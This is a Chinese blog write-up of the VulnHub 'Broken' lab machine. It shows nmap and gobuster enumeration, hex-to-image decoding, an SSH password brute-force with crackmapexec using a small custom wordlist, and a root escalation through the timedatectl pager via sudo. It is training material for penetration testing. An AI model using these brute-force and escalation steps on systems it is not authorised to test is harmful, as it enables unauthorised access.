---
date: 2023-07-31T07:53:59+08:00
title : 'VulnHub-Broken'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
# Nmap 7.94 scan initiated Sun Jul 30 19:38:36 2023 as: nmap -sT -sC -sV -O -A -p22,80 -o nmap_details.txt 192.168.150.136
Nmap scan report for 192.168.150.136
Host is up (0.0046s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 39:5e:bf:8a:49:a3:13:fa:0d:34:b8:db:26:57:79:a7 (RSA)
|   256 20:d7:72:be:30:6a:27:14:e1:e6:c2:16:7a:40:c8:52 (ECDSA)
|_  256 84:a0:9a:59:61:2a:b7:1e:dd:6e:da:3b:91:f9:a0:c6 (ED25519)
80/tcp open  http    Apache httpd 2.4.18
|_http-title: Index of /
| http-ls: Volume /
| SIZE  TIME              FILENAME
| 55K   2019-08-09 01:20  README.md
| 1.1K  2019-08-09 01:21  gallery.html
| 259K  2019-08-09 01:11  img_5terre.jpg
| 114K  2019-08-09 01:11  img_forest.jpg
| 663K  2019-08-09 01:11  img_lights.jpg
| 8.4K  2019-08-09 01:11  img_mountains.jpg
|_
|_http-server-header: Apache/2.4.18 (Ubuntu)
MAC Address: 00:0C:29:05:05:03 (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.9
Network Distance: 1 hop
Service Info:
Host: 127.0.1.1; OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ gobuster dir -u http://192.168.150.136 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,txt,php,zip
/.html                (Status: 403) [Size: 295]
/gallery.html         (Status: 200) [Size: 1095]
/server-status        (Status: 403) [Size: 303]
```

打开浏览器访问网页，看到了主页上的图片和.md文件

我们将这些图片和文件下载下来

```text
#exiftool *.jpg 查看图片隐写情况
```

发现并无明显隐写

打开README.md发现里面是十六进制字节码

```text
$ xxd -r -ps README.md > readme.bin
```

将README.md中的十六进制字节码还原成二进制

```text
$ strings readme.bin |head -n 2
JFIF
Compressed by jpeg-recompress
```

发现是jfif文件

```text
$ cp readme.bin readme.jpeg
```

建立一个字典dir.dir：

```text
Bob
bob
BROKEN
broken
5terre
forest
lights
mountains
avrahamcohen

$ crackmapexec ssh 192.168.150.136 -u dir.dir -p dir.dir --continue-on-success进行爆破
SSH         192.168.150.136 22     192.168.150.136  [+] broken:broken
```

成功爆破

```text
broken@ubuntu:~$ sudo -l
Matching Defaults entries for broken on ubuntu:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User broken may run the following commands on ubuntu:
    (ALL) NOPASSWD: /usr/bin/timedatectl
    (ALL) NOPASSWD: /sbin/reboot
broken@ubuntu:~$sudo timedatectl list-timezones
```

底部输入!/bin/bash  确认后提权成功

```text
root@ubuntu:~# id
uid=0(root) gid=0(root) groups=0(root)
```

本机无flag文件，到此结束
